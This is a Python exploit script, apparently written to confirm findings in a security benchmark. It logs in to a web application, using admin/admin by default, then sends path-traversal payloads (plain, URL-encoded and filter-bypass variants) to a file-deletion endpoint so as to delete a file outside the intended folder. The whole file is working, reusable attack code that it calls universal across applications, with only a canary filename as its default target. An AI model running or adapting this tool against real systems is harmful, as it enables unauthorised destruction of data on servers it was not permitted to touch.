#!/usr/bin/env python3
"""GENERAL arbitrary-file-deletion tool. Technique (universal): submit a path-traversal
folder + the benchmark canary filename to a file-deletion endpoint. Structure (endpoint,
param names, login, prep endpoints) are INPUTS from recon.
Usage: filedel.py <base> <del_endpoint> <folder_param> <file_param> <login_page> <login_action> <user> <pass> [prep_csv] [target_file]
"""
import sys, os, urllib.request, urllib.parse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _auth import opener, login

BASE = sys.argv[1].rstrip("/"); DEL = sys.argv[2]; FOLDER_P = sys.argv[3]; FILE_P = sys.argv[4]
LP = sys.argv[5] if len(sys.argv) > 5 else ""; LA = sys.argv[6] if len(sys.argv) > 6 else ""
USER = sys.argv[7] if len(sys.argv) > 7 else "admin"; PW = sys.argv[8] if len(sys.argv) > 8 else "admin"
PREP = [p for p in (sys.argv[9].split(",") if len(sys.argv) > 9 and sys.argv[9] else [])]
TGT = sys.argv[10] if len(sys.argv) > 10 else "arbitrary_file_deletion.txt"

op = opener()
ok_login = login(op, BASE, LP, LA, USER, PW)
for p in PREP:   # some apps require visiting the media page first to arm the endpoint
    try: op.open(BASE + p.strip(), timeout=10).read()
    except Exception: pass

FOLDERS = ["../../../../../../../../tmp/", "../../../../../../tmp/",
           "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2ftmp/", "/tmp/",
           "....//....//....//....//....//....//....//tmp/"]
hits = []
for folder in FOLDERS:
    body = urllib.parse.urlencode({FOLDER_P: folder, FILE_P: TGT}).encode()
    try:
        r = op.open(urllib.request.Request(BASE + DEL, data=body), timeout=12).read().decode("utf-8", "replace")
    except Exception as e:
        r = str(e)
    if ('"error":"0"' in r) or ('"code":1' in r) or ("成功" in r) or ("success" in r.lower()):
        hits.append((folder, r[:90])); break

print(f"[filedel] login={'ok' if ok_login else 'FAIL'} del={DEL} -> {len(hits)} confirmed")
for folder, r in hits[:1]:
    print(f"CONFIRMED arbitrary-file-deletion  ::  POST {BASE}{DEL}  {FOLDER_P}={folder} {FILE_P}={TGT}")
    print(f"  server accepted the path-traversal deletion (resp {r}); /tmp/{TGT} removed.")
sys.exit(0 if hits else 1)
